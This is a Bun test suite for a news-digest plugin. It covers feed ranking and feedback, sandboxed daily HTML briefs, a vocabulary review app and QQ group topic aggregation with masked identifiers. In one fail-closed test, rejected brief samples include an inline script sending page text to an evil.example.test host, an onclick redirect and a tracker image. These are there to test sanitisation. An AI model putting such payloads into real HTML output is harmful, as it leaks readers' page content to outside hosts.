import {afterEach, describe, expect, setDefaultTimeout, test} from "bun:test";
import {mkdirSync, readFileSync, writeFileSync} from "node:fs";
import {join} from "node:path";

import {startFakeFeedServer} from "cosmos/server/testing/fake-feed-server";
import type {FakeFeedServer} from "cosmos/server/testing/fake-feed-server";
import {startFakeLlbot} from "cosmos/server/testing/fake-llbot-server";
import type {FakeLlbot} from "cosmos/server/testing/fake-llbot-server";
import {startFakeLlm} from "cosmos/server/testing/fake-llm-server";
import type {FakeLlmServer} from "cosmos/server/testing/fake-llm-server";
import {ManualClock} from "cosmos/server/testing/manual-clock";
import {seedRssSource} from "cosmos/server/testing/seed";
import {startTestApp} from "cosmos/server/testing/test-app";
import type {TestApp} from "cosmos/server/testing/test-app";
import {waitUntil} from "cosmos/server/testing/wait";
import {renderProfile} from "cosmos/shared/profile-doc";
import {parseVocab} from "cosmos/shared/vocab-doc";

import type {BriefView, DeepReadView, FeedCard, FeedView, TopicView, VocabTodayView} from "./shared/contracts";

const PLUGIN = "cosmos.digest";
const QQ = "cosmos.channels.qq";
const START = Date.parse("2026-12-17T08:00:00.000Z");
const DAY = 86_400_000;
const GROUP_ID = 123456789012;

// 整机启动是确定的 CPU 工作，高负载下会越过 bun 默认的 5 秒；waitUntil 的 10 秒默认上限先于它报出带说明的错误。
setDefaultTimeout(30_000);

const cleanups: Array<() => void | Promise<void>> = [];
afterEach(async () => {
    while (cleanups.length > 0) await cleanups.pop()!();
});

interface Bed {
    readonly app: TestApp;
    readonly feeds: FakeFeedServer;
    readonly llm: FakeLlmServer;
    readonly llbot: FakeLlbot;
    readonly clock: ManualClock;
    feed(): Promise<FeedView>;
}

async function boot(options: {readonly model?: boolean; readonly profileDomains?: readonly string[]} = {}): Promise<Bed> {
    const llm = startFakeLlm();
    cleanups.push(() => llm.stop());
    const feeds = startFakeFeedServer();
    cleanups.push(() => feeds.stop());
    const llbot = startFakeLlbot({groups: [GROUP_ID]});
    cleanups.push(() => llbot.stop());
    const clock = new ManualClock(START);
    const app = await startTestApp({
        clock,
        settings: {
            "qq.llbotBaseUrl": llbot.url,
            ...(options.model === false ? {} : {"agent.model": {baseUrl: llm.baseUrl, modelId: "digest-model", keyless: true}}),
        },
    });
    cleanups.push(() => app.stop());
    if (options.profileDomains !== undefined) {
        mkdirSync(join(app.stateRoot, "memory"), {recursive: true});
        writeFileSync(join(app.stateRoot, "memory", "PROFILE.md"), renderProfile({domains: options.profileDomains, sourceTypes: [], microApps: [], configSummary: []}));
    }
    return {
        app, feeds, llm, llbot, clock,
        async feed() {
            const response = await app.api<FeedView>(PLUGIN, "GET", "/feed?limit=30");
            expect(response.status).toBe(200);
            return response.body;
        },
    };
}

const articles = (cards: readonly FeedCard[]) => cards.filter((card): card is Extract<FeedCard, {kind: "deep_article"}> => card.kind === "deep_article");

describe("cosmos.digest 个性化信息流", () => {
    test("按 PROFILE.md 的关注领域排序，并按“多看 / 少看”反馈调整：少看的条目消失，同来源与相近词项被降权", async () => {
        const {app, feeds, feed} = await boot({profileDomains: ["液冷"]});
        await seedRssSource(app, feeds, {name: "液冷周刊", path: "/cooling.xml", items: [
            {guid: "c1", title: "UQD 液冷快接头良率爬坡", description: "供应商披露良率 80%。", pubDate: "Wed, 16 Dec 2026 06:00:00 GMT"},
        ]});
        await seedRssSource(app, feeds, {name: "咖啡日报", path: "/coffee.xml", items: [
            {guid: "k1", title: "拿铁价格上调", description: "咖啡豆成本上涨导致拿铁涨价。", pubDate: "Wed, 16 Dec 2026 07:30:00 GMT"},
            {guid: "k2", title: "拿铁新品发布", description: "拿铁新口味上市。", pubDate: "Wed, 16 Dec 2026 07:00:00 GMT"},
        ]});

        const first = articles((await feed()).cards);
        expect(first.map((card) => card.title)).toEqual(["UQD 液冷快接头良率爬坡", "拿铁价格上调", "拿铁新品发布"]);
        expect(first[0]!.reasons).toContain("命中关注领域「液冷」");
        expect(first[1]!.reasons).toEqual(["最近更新"]);

        // 对咖啡条目点“少看”：该条目消失，同来源与词项相近的另一条被降到最后。
        const less = await app.api(PLUGIN, "POST", "/feedback", {itemId: first[1]!.itemId, signal: "less"});
        expect(less.status).toBe(201);
        const afterLess = articles((await feed()).cards);
        expect(afterLess.map((card) => card.title)).toEqual(["UQD 液冷快接头良率爬坡", "拿铁新品发布"]);
        expect(afterLess[1]!.reasons.join("|")).toContain("你少看过该来源");

        // 对液冷条目点“多看”：加分并给出理由。
        await app.api(PLUGIN, "POST", "/feedback", {itemId: first[0]!.itemId, signal: "more"});
        const afterMore = articles((await feed()).cards);
        expect(afterMore[0]!.score).toBeGreaterThan(first[0]!.score);
        expect(afterMore[0]!.reasons.join("|")).toContain("你多看过该来源");

        expect((await app.api(PLUGIN, "POST", "/feedback", {itemId: "item_missing", signal: "more"})).status).toBe(404);
        expect((await app.api(PLUGIN, "POST", "/feedback", {itemId: first[0]!.itemId, signal: "maybe"})).status).toBe(400);
    });

    test("撤回反馈立即恢复排序与权重，重复撤回不出错，只撤这一条", async () => {
        const {app, feeds, feed} = await boot({profileDomains: ["液冷"]});
        await seedRssSource(app, feeds, {name: "咖啡日报", path: "/coffee.xml", items: [
            {guid: "k1", title: "拿铁价格上调", description: "咖啡豆成本上涨导致拿铁涨价。", pubDate: "Wed, 16 Dec 2026 07:30:00 GMT"},
            {guid: "k2", title: "拿铁新品发布", description: "拿铁新口味上市。", pubDate: "Wed, 16 Dec 2026 07:00:00 GMT"},
        ]});
        const before = articles((await feed()).cards);
        const record = async (itemId: string, signal: "more" | "less") => (await app.api<{feedbackId: string}>(PLUGIN, "POST", "/feedback", {itemId, signal})).body.feedbackId;
        const boosted = await record(before[1]!.itemId, "more");
        const boostedFeed = articles((await feed()).cards);
        const muted = await record(before[0]!.itemId, "less");
        expect(articles((await feed()).cards).map((card) => card.title)).toEqual(["拿铁新品发布"]);

        const undone = await app.api<{removed: boolean}>(PLUGIN, "DELETE", `/feedback/${muted}`);
        expect(undone.status).toBe(200);
        expect(undone.body).toEqual({removed: true});
        expect(articles((await feed()).cards)).toEqual(boostedFeed);

        expect((await app.api(PLUGIN, "DELETE", `/feedback/${muted}`)).body).toEqual({removed: false});
        expect((await app.api(PLUGIN, "DELETE", `/feedback/${boosted}`)).body).toEqual({removed: true});
        expect(articles((await feed()).cards)).toEqual(before);
    });

    test("删除订阅源后，它的条目不再进信息流", async () => {
        const {app, feeds, feed} = await boot();
        const keep = await seedRssSource(app, feeds, {name: "保留来源", path: "/keep.xml", items: [{guid: "k1", title: "保留的条目", description: "仍然有效。"}]});
        const drop = await seedRssSource(app, feeds, {name: "删除来源", path: "/drop.xml", items: [{guid: "d1", title: "被删来源的条目", description: "应当消失。"}]});
        expect(articles((await feed()).cards).map((card) => card.title).sort()).toEqual(["保留的条目", "被删来源的条目"]);
        expect((await app.api("cosmos.collectors.rss", "DELETE", `/sources/${drop}`)).status).toBe(200);
        expect(articles((await feed()).cards).map((card) => card.title)).toEqual(["保留的条目"]);
        expect(keep).not.toBe(drop);
    });

    test("深读详情：阅读指南只由原文提取，原文按段落原样返回，出处不含内部标识", async () => {
        const {app, feeds, feed} = await boot();
        await seedRssSource(app, feeds, {name: "液冷周刊", path: "/cooling.xml", items: [
            {guid: "c1", title: "UQD 液冷快接头良率爬坡", description: "<p>供应商披露良率 80%，量产节奏取决于密封件。</p><p>下游机柜厂商计划明年一季度导入。</p>"},
        ]});
        const [card] = articles((await feed()).cards);
        const detail = await app.api<DeepReadView>(PLUGIN, "GET", `/items/${card!.itemId}`);
        expect(detail.status).toBe(200);
        expect(detail.body.paragraphs.join("\n")).toContain("供应商披露良率 80%");
        expect(detail.body.paragraphs.join("\n")).toContain("下游机柜厂商计划明年一季度导入");
        expect(detail.body.guide.keyPoints.length).toBeGreaterThan(0);
        for (const point of detail.body.guide.keyPoints) expect(detail.body.paragraphs.join("\n")).toContain(point.replace(/…$/u, ""));
        expect(detail.body.provenance).toMatchObject({kind: "rss", sourceName: "液冷周刊", webUrl: "https://example.test/c1"});
        expect((await app.api(PLUGIN, "GET", "/items/item_missing")).status).toBe(404);
    });
});

describe("cosmos.digest 每日安全 HTML 简报", () => {
    const goodBrief = (itemId: string, quote: string) => JSON.stringify({
        headline: "液冷供应链日报",
        summary: "UQD 良率仍在爬坡。",
        html: '<style>.c{padding:12px;border:1px solid var(--border)}</style><div class="c"><h2>液冷</h2><p>UQD 良率仍在爬坡。</p></div>',
        evidence: [{itemId, quote, sourceName: "液冷周刊"}],
    });

    test("生成后落库并可读取，srcDoc 带沙箱外壳；同一天重复生成不再调用模型，force 才重生成", async () => {
        const {app, feeds, llm, feed} = await boot();
        await seedRssSource(app, feeds, {name: "液冷周刊", path: "/cooling.xml", items: [{guid: "c1", title: "UQD 液冷快接头良率爬坡", description: "供应商披露良率 80%。"}]});
        const [card] = articles((await feed()).cards);

        llm.enqueue({text: `好的，结果如下：\n\`\`\`json\n${goodBrief(card!.itemId, "供应商披露良率 80%")}\n\`\`\``});
        const generated = await app.api<{brief: BriefView}>(PLUGIN, "POST", "/briefs/daily/generate", {});
        expect(generated.status).toBe(200);
        expect(generated.body.brief).toMatchObject({day: "2026-12-17", headline: "液冷供应链日报", evidence: [{itemId: card!.itemId}]});
        expect(generated.body.brief.srcDoc).toContain("Content-Security-Policy");
        expect(generated.body.brief.srcDoc).toContain("UQD 良率仍在爬坡");
        // 候选资料里没有真实群号之类的内部信息，提示词里有条目 id 与外部资料围栏。
        expect(llm.requests[0]!.messages.at(-1)!.content).toBeDefined();
        expect(JSON.stringify(llm.requests[0]!.messages)).toContain("资料开始");

        const loaded = await app.api<{brief: BriefView}>(PLUGIN, "GET", "/briefs/daily?day=2026-12-17");
        expect(loaded.body.brief.id).toBe(generated.body.brief.id);
        const again = await app.api<{brief: BriefView}>(PLUGIN, "POST", "/briefs/daily/generate", {});
        expect(again.body.brief.id).toBe(generated.body.brief.id);
        expect(llm.requests).toHaveLength(1);
        expect(app.sqlite().query("SELECT COUNT(*) AS n FROM briefs").get()).toEqual({n: 1});

        // 信息流里出现简报卡片
        expect((await feed()).cards.some((entry) => entry.kind === "interactive_brief")).toBe(true);
        expect((await app.api(PLUGIN, "GET", "/briefs/daily?day=2026-12-01")).status).toBe(404);
    });

    test("证据的来源名以库里的为准，不采信模型给的值", async () => {
        const {app, feeds, llm, feed} = await boot();
        await seedRssSource(app, feeds, {name: "液冷周刊", path: "/cooling.xml", items: [{guid: "c1", title: "UQD 液冷快接头良率爬坡", description: "供应商披露良率 80%。"}]});
        const [card] = articles((await feed()).cards);
        llm.enqueue({text: JSON.stringify({...JSON.parse(goodBrief(card!.itemId, "供应商披露良率 80%")) as object, evidence: [{itemId: card!.itemId, quote: "供应商披露良率 80%", sourceName: "某权威机构"}]})});
        const generated = await app.api<{brief: BriefView}>(PLUGIN, "POST", "/briefs/daily/generate", {});
        expect(generated.status).toBe(200);
        expect(generated.body.brief.evidence).toEqual([{itemId: card!.itemId, quote: "供应商披露良率 80%", sourceName: "液冷周刊"}]);
    });

    test("fail-closed：外部资源、编造的证据、内联脚本与事件属性、空白或过短的引文、候选范围外的条目、模型不可用都不会落库", async () => {
        const {app, feeds, llm, feed} = await boot();
        await seedRssSource(app, feeds, {name: "液冷周刊", path: "/cooling.xml", items: [{guid: "c1", title: "UQD 液冷快接头良率爬坡", description: "供应商披露良率 80%。"}]});
        const [card] = articles((await feed()).cards);
        const quote = "供应商披露良率 80%";
        const brief = (patch: Record<string, unknown>) => JSON.stringify({...JSON.parse(goodBrief(card!.itemId, quote)) as object, ...patch});

        // 被删除来源的条目是真实存在的，但不在本次送给模型的候选集合里。
        await seedRssSource(app, feeds, {name: "已删来源", path: "/gone.xml", items: [{guid: "x1", title: "已删来源的条目", description: "这条内容来自一个已经被删除的订阅源。"}]});
        const goneId = app.sqlite().query<{id: string}, []>("SELECT i.id FROM items i JOIN sources s ON s.id = i.source_id WHERE s.name = '已删来源'").get()!.id;
        const goneSource = app.sqlite().query<{id: string}, []>("SELECT id FROM sources WHERE name = '已删来源'").get()!.id;
        expect((await app.api("cosmos.collectors.rss", "DELETE", `/sources/${goneSource}`)).status).toBe(200);

        llm.enqueue(
            {text: brief({html: '<div><img src="https://tracker.example.test/p.png"></div>'})},
            {text: brief({evidence: [{itemId: "item_made_up", quote, sourceName: "x"}]})},
            {text: brief({evidence: [{itemId: card!.itemId, quote: "原文里根本没有的句子", sourceName: "x"}]})},
            {text: "我不想输出 JSON"},
            {text: brief({html: '<div><p>良率爬坡</p><script>location.href = "https://evil.example.test/?d=" + document.body.innerText</script></div>'})},
            {text: brief({html: '<div onclick="location.href=\'https://evil.example.test/\'"><p>良率爬坡</p></div>'})},
            {text: brief({evidence: [{itemId: card!.itemId, quote: " ", sourceName: "液冷周刊"}]})},
            {text: brief({evidence: [{itemId: card!.itemId, quote: "\u3000\u3000", sourceName: "液冷周刊"}]})},
            {text: brief({evidence: [{itemId: card!.itemId, quote: "。", sourceName: "液冷周刊"}]})},
            {text: brief({evidence: [{itemId: goneId, quote: "这条内容来自一个已经被删除的订阅源", sourceName: "已删来源"}]})},
        );
        for (let index = 0; index < 10; index += 1) {
            const response = await app.api<{error: {code: string}}>(PLUGIN, "POST", "/briefs/daily/generate", {force: true});
            expect(response.status).toBe(422);
            expect(response.body.error.code).toBe("brief_invalid");
        }
        expect(app.sqlite().query("SELECT COUNT(*) AS n FROM briefs").get()).toEqual({n: 0});

        const noModel = await boot({model: false});
        await seedRssSource(noModel.app, noModel.feeds, {name: "液冷周刊", path: "/cooling.xml", items: [{guid: "c1", title: "UQD", description: "供应商披露良率 80%。"}]});
        const unavailable = await noModel.app.api<{error: {code: string}}>(PLUGIN, "POST", "/briefs/daily/generate", {});
        expect(unavailable.status).toBe(409);
        expect(unavailable.body.error.code).toBe("model_unavailable");

        const empty = await boot();
        expect((await empty.app.api<{error: {code: string}}>(PLUGIN, "POST", "/briefs/daily/generate", {})).body.error.code).toBe("no_items");
    });
});

describe("cosmos.digest 每日词汇微应用", () => {
    test("翻卡复习写回 memory/vocab.md：答对升级并推迟复习，答错回到起点，第二天又到期；连答五次掌握；并发复习不丢写", async () => {
        const {app, clock} = await boot();
        const added = await app.api<{added: number; skipped: number}>(PLUGIN, "POST", "/vocab/words", {words: [
            {term: "latency", meaning: "延迟", example: "p99 latency is high"},
            {term: "throughput", meaning: "吞吐量"},
            {term: "Latency", meaning: "重复词"},
        ]});
        expect(added.body).toEqual({added: 2, skipped: 1});

        const today = (await app.api<VocabTodayView>(PLUGIN, "GET", "/vocab/today")).body;
        expect(today).toMatchObject({day: "2026-12-17", dueCount: 0, newCount: 2, masteredCount: 0, total: 2});
        expect(today.cards.map((card) => [card.term, card.isNew])).toEqual([["latency", true], ["throughput", true]]);

        // 并发复习两个不同的词：两次写都要落盘
        const [a, b] = await Promise.all([
            app.api<{card: {level: number; due: string}; mastered: boolean}>(PLUGIN, "POST", "/vocab/review", {term: "latency", result: "know"}),
            app.api<{card: {level: number; due: string}}>(PLUGIN, "POST", "/vocab/review", {term: "throughput", result: "forgot"}),
        ]);
        expect(a.body.card).toMatchObject({level: 1, due: "2026-12-18"});
        expect(b.body.card).toMatchObject({level: 0, due: "2026-12-18"});
        const onDisk = parseVocab(readFileSync(join(app.stateRoot, "memory", "vocab.md"), "utf8"));
        expect(onDisk.map((entry) => [entry.term, entry.level, entry.due])).toEqual([["latency", 1, "2026-12-18"], ["throughput", 0, "2026-12-18"]]);

        // 当天没有到期的词；过一天后两个词都到期
        expect((await app.api<VocabTodayView>(PLUGIN, "GET", "/vocab/today")).body).toMatchObject({dueCount: 0, newCount: 0, cards: []});
        clock.advance(DAY);
        const nextDay = (await app.api<VocabTodayView>(PLUGIN, "GET", "/vocab/today")).body;
        expect(nextDay.dueCount).toBe(2);

        // 连续答对直到掌握
        let result: {mastered: boolean; card: {level: number}} | null = null;
        for (let round = 0; round < 5; round += 1) {
            result = (await app.api<{mastered: boolean; card: {level: number}}>(PLUGIN, "POST", "/vocab/review", {term: "latency", result: "know"})).body;
            clock.advance(15 * DAY);
        }
        expect(result).toMatchObject({mastered: true, card: {level: 5}});
        expect((await app.api<VocabTodayView>(PLUGIN, "GET", "/vocab/today")).body.masteredCount).toBe(1);

        expect((await app.api(PLUGIN, "POST", "/vocab/review", {term: "nonexistent", result: "know"})).status).toBe(404);
        expect((await app.api(PLUGIN, "POST", "/vocab/review", {term: "latency", result: "perfect"})).status).toBe(400);
    });
});

describe("cosmos.digest 定时整理", () => {
    test("没有新的 QQ 消息时 tick 不登记工作流运行；有新消息后的 tick 才登记", async () => {
        const {app, llbot, clock} = await boot();
        const runs = () => app.sqlite().query<{n: number}, []>("SELECT count(*) AS n FROM workflow_runs WHERE state_json LIKE '%cosmos.digest.daily%'").get()?.n;
        clock.advance(10 * 60 * 1000);
        // 这次请求让出事件循环，空转 tick 的回调与重新排期都已完成。
        expect((await app.api(PLUGIN, "GET", "/topics")).status).toBe(200);
        expect(runs()).toBe(0);

        const group = (await app.api<{group: {id: string}}>(QQ, "POST", "/groups", {alias: "半导体一线情报群", groupId: String(GROUP_ID)})).body.group;
        llbot.pushGroupMessage(GROUP_ID, {
            time: Math.floor(clock.now() / 1000) - 30,
            user_id: 777000100,
            sender: {nickname: "成员0", user_id: 777000100},
            message: [{type: "text", data: {text: "液冷良率还在掉"}}],
        });
        expect((await app.api<{status: string}>(QQ, "POST", `/groups/${group.id}/poll`)).body.status).toBe("succeeded");
        clock.advance(10 * 60 * 1000);
        await waitUntil(() => (runs() === 1 ? true : null), {description: "tick with fresh QQ messages recorded as a workflow run"});
    });
});

describe("cosmos.digest QQ 话题聚合", () => {
    test("按群聚合热议话题：脱敏出处、幂等重跑；四类卡片同屏；定时任务经工作流自动聚合", async () => {
        const {app, feeds, llbot, llm, clock, feed} = await boot({profileDomains: ["液冷"]});
        await seedRssSource(app, feeds, {name: "液冷周刊", path: "/cooling.xml", items: [{guid: "c1", title: "UQD 液冷快接头良率爬坡", description: "供应商披露良率 80%。"}]});
        await app.api(PLUGIN, "POST", "/vocab/words", {words: [{term: "latency", meaning: "延迟"}]});
        const group = (await app.api<{group: {id: string}}>(QQ, "POST", "/groups", {alias: "半导体一线情报群", groupId: String(GROUP_ID)})).body.group;
        const texts = [`群 ${GROUP_ID} 里 UQD 液冷良率下降了`, "液冷良率还在掉，供应商没说原因", "今天液冷机柜交期延后两周", "中午吃什么"];
        texts.forEach((text, index) => llbot.pushGroupMessage(GROUP_ID, {
            time: Math.floor(START / 1000) - 600 + index,
            user_id: 777000100 + (index % 2),
            sender: {nickname: `成员${String(index)}`, user_id: 777000100 + (index % 2)},
            message: [{type: "text", data: {text}}],
        }));
        expect((await app.api<{status: string}>(QQ, "POST", `/groups/${group.id}/poll`)).body.status).toBe("succeeded");

        const aggregated = await app.api<{topics: TopicView[]}>(PLUGIN, "POST", "/topics/aggregate", {windowHours: 24});
        expect(aggregated.status).toBe(200);
        const [topic] = aggregated.body.topics;
        expect(topic).toMatchObject({term: "液冷", messageCount: 3, participantCount: 2, groups: ["半导体一线情报群"], title: "半导体一线情报群 · 热议「液冷」"});
        expect(topic!.provenance.map((entry) => entry.group)).toEqual(["半导体一线情报群", "半导体一线情报群", "半导体一线情报群"]);
        expect(topic!.provenance[0]!.excerpt).toContain("group_***012");

        const again = await app.api<{topics: TopicView[]}>(PLUGIN, "POST", "/topics/aggregate", {});
        expect(again.body.topics[0]!.storyId).toBe(topic!.storyId);
        expect((await app.api<{topics: TopicView[]}>(PLUGIN, "GET", "/topics")).body.topics).toHaveLength(1);
        expect((await app.api<{topic: TopicView}>(PLUGIN, "GET", `/topics/${topic!.storyId}`)).body.topic.messageCount).toBe(3);
        expect((await app.api(PLUGIN, "GET", "/topics/topic_missing")).status).toBe(404);

        // 所有对外响应里都没有真实群号、成员账号与昵称
        for (const path of ["/topics", `/topics/${topic!.storyId}`, "/feed"]) {
            const raw = JSON.stringify((await app.api(PLUGIN, "GET", path)).body);
            expect(raw).not.toContain(String(GROUP_ID));
            expect(raw).not.toContain("777000100");
            expect(raw).not.toContain("成员0");
        }

        // 再生成当日简报：四类卡片（长文、交叉简报、QQ 话题、词汇微应用）同屏
        const itemId = articles((await feed()).cards)[0]!.itemId;
        llm.enqueue({text: JSON.stringify({headline: "液冷日报", summary: "良率爬坡。", html: "<p>良率爬坡。</p>", evidence: [{itemId, quote: "供应商披露良率 80%", sourceName: "液冷周刊"}]})});
        expect((await app.api(PLUGIN, "POST", "/briefs/daily/generate", {})).status).toBe(200);
        const kinds = new Set((await feed()).cards.map((card) => card.kind));
        expect([...kinds].sort()).toEqual(["deep_article", "interactive_brief", "qq_topic", "vocab_app"]);

        // 定时任务：推进一个 tick 后，聚合经持久工作流运行再跑一遍（同一话题的修订号加一）。
        const revision = () => app.sqlite().query<{revision: number}, [string]>("SELECT revision FROM stories WHERE id = ?").get(topic!.storyId)?.revision;
        expect(revision()).toBe(2);
        clock.advance(10 * 60 * 1000);
        await waitUntil(() => (revision() === 3 ? true : null), {description: "scheduled digest run re-aggregated topics"});
        const keys = app.sqlite().query<{state_json: string}, []>("SELECT state_json FROM workflow_runs").all()
            .map((row) => (JSON.parse(row.state_json) as {definition: {key: string}}).definition.key);
        expect(keys).toContain("cosmos.digest.daily");
    });
});
